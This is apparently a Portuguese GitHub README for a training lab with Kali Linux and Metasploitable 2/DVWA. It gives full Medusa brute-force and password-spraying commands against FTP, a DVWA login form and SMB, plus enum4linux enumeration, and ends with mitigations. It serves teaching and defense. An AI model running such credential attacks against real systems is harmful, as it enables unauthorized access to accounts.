# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da **DIO (Digital Innovation One)** com foco em **Segurança Ofensiva e Defensiva**. O repositório documenta a montagem de um laboratório controlado com **Kali Linux** e **Metasploitable 2** (incluindo **DVWA**) no VirtualBox, simulações controladas de ataques de força bruta e *password spraying* com o **Medusa**, além de recomendações práticas de mitigação.

> **Aviso Ético e Legal:** Todo o conteúdo, comandos, scripts e wordlists deste repositório destinam-se exclusivamente a **fins educacionais** em **ambientes isolados e autorizados** (como máquinas virtuais locais configuradas em rede *host-only*). Executar testes de força bruta contra sistemas sem autorização prévia é ilegal.

## Objetivos de Aprendizagem

- Compreender como funcionam ataques de força bruta, dicionário, *password spraying* e *credential stuffing* em diferentes serviços (FTP, Web e SMB).
- Utilizar o **Kali Linux** e o **Medusa** para auditoria controlada de credenciais fracas.
- Criar e organizar *wordlists* simples e reproduzíveis para testes em laboratório.
- Documentar metodologia, comandos, validação de resultados e evidências de forma clara.
- Propor medidas de mitigação eficazes contra ataques automatizados de autenticação.

## Arquitetura do Laboratório

![Arquitetura do Laboratório Host-Only](images/arquitetura-lab.png)

| Máquina Virtual | Sistema Operacional | Função | IP de Exemplo (Host-Only) |
| :--- | :--- | :--- | :--- |
| Atacante | Kali Linux | Auditoria e execução do Medusa | `192.168.56.101` |
| Alvo | Metasploitable 2 / DVWA | Serviços intencionalmente vulneráveis | `192.168.56.102` |

> Substitua os endereços `192.168.56.x` pelos IPs reais obtidos no seu ambiente com `ip a` ou `ifconfig`.

## Estrutura do Repositório

```text
.
├── README.md
├── LICENSE
├── .gitignore
├── docs/
│   ├── 01-tipos-de-ataques.md
│   ├── 02-comparativo-ferramentas.md
│   ├── 03-configuracao-laboratorio.md
│   └── 04-mitigacao-e-defesa.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
├── scripts/
│   ├── gerar_wordlist.py
│   └── verificar_lab.sh
└── images/
    ├── arquitetura-lab.png
    └── README.md
```

## Passo a Passo Rápido

### 1. Configurar o ambiente e validar conectividade

Configure ambas as VMs no VirtualBox com o adaptador de rede em modo **Rede Exclusiva de Hospedeiro (Host-Only)**. O guia detalhado está em [docs/03-configuracao-laboratorio.md](docs/03-configuracao-laboratorio.md).

Com as duas VMs ligadas, execute o script auxiliar no Kali Linux para validar ping e portas dos serviços (FTP, HTTP e SMB):

```bash
chmod +x scripts/verificar_lab.sh
./scripts/verificar_lab.sh 192.168.56.102
```

### 2. Preparar ou gerar wordlists

O repositório já inclui listas mínimas em `wordlists/users.txt` e `wordlists/passwords.txt` para testes rápidos no laboratório. Caso queira gerar variações personalizadas de laboratório (capitalização, sufixos numéricos e símbolos), utilize o script Python incluído:

```bash
python3 scripts/gerar_wordlist.py --base msfadmin admin user --output wordlists/custom_passwords.txt
```

### 3. Cenário 1 — Força Bruta em FTP (porta 21)

O serviço FTP do Metasploitable 2 (`vsftpd`) é utilizado para testar combinações de usuário e senha em texto claro:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```

**Parâmetros utilizados:**
- `-h`: IP do alvo no laboratório.
- `-U`: arquivo com a lista de usuários.
- `-P`: arquivo com a lista de senhas.
- `-M ftp`: módulo do Medusa para o protocolo FTP.
- `-t 4`: número de threads paralelas (reduz sobrecarga no lab).
- `-f`: interrompe o teste após encontrar a primeira credencial válida.

**Validação:** caso uma credencial válida seja retornada (exemplo didático: `msfadmin`), confirme o acesso no ambiente de teste:

```bash
ftp 192.168.56.102
```

### 4. Cenário 2 — Automação em Formulário Web (DVWA)

No DVWA (acessível em `http://192.168.56.102/dvwa/`), é possível testar o módulo `web-form` do Medusa usando o método `POST` e uma string de falha para identificar respostas incorretas (como `Login failed`):

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php^username=^USER^&password=^PASS^&Login=Login" \
  -m FORM-DATA:"post" \
  -m DENY-SIGNAL:"Login failed" \
  -t 2 -f
```

> **Observação:** Em níveis mais altos de segurança do DVWA, o formulário usa tokens CSRF e atrasos propositais, o que bloqueia tentativas diretas simples como a acima — um excelente exemplo prático da eficácia de controles defensivos. Em versões do DVWA com `PHPSESSID` e `user_token` obrigatórios, é necessário ajustar a requisição ou utilizar ferramentas que gerenciem sessão/CSRF.

### 5. Cenário 3 — Enumeração e Password Spraying em SMB (portas 139/445)

Primeiro, realize a enumeração de usuários e compartilhamentos no serviço Samba do laboratório:

```bash
enum4linux -a 192.168.56.102
```

Em seguida, execute um teste controlado de *password spraying* (uma única senha comum testada contra vários usuários, evitando bloqueio imediato de contas em ambientes reais):

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p "msfadmin" -M smbnt -t 2
```

Para validar o acesso a compartilhamentos no laboratório:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

## Principais Medidas de Mitigação

Um resumo prático das defesas (detalhadas em [docs/04-mitigacao-e-defesa.md](docs/04-mitigacao-e-defesa.md)):

| Serviço / Camada | Risco Observado | Mitigação Recomendada |
| :--- | :--- | :--- |
| **Autenticação Geral** | Senhas fracas, reutilizadas ou padrão | Política de senhas fortes, proibição de senhas padrão e **MFA** |
| **FTP (porta 21)** | Credenciais e dados em texto claro | Substituir por **SFTP** ou **FTPS** e restringir por firewall |
| **Formulários Web (HTTP)** | Tentativas ilimitadas automatizadas | *Rate limiting*, bloqueio temporário, CAPTCHA, **tokens CSRF** e HTTPS |
| **SMB (portas 139/445)** | Enumeração de usuários e *password spraying* | Desabilitar SMBv1, restringir exposição à rede interna, ativar SMB Signing e monitoramento |
| **Monitoramento** | Ausência de visibilidade sobre falhas repetidas | Logs centralizados (SIEM), alertas de falhas e ferramentas como **Fail2ban** |

## Registro de Estudos (Trilha do Desafio DIO)

- [x] Introdução e fundamentos de ataques de força bruta
- [x] Principais tipos de ataques (*Brute Force*, Dicionário, *Password Spraying*, *Credential Stuffing*)
- [x] Panorama de ferramentas no Kali Linux (Medusa, Hydra, Ncrack, John the Ripper, WPScan, Patator)
- [x] Documentação do ambiente Kali Linux + Metasploitable 2 + DVWA
- [x] Criação de wordlists e script auxiliar em Python
- [x] Documentação dos comandos com Medusa (FTP, DVWA e SMB)
- [x] Recomendações de mitigação e endurecimento (*hardening*)
- [ ] Adicionar capturas de tela reais da execução na pasta `/images` (opcional)

## Licença

Distribuído sob a licença **MIT**. Consulte o arquivo [LICENSE](LICENSE) para mais informações.
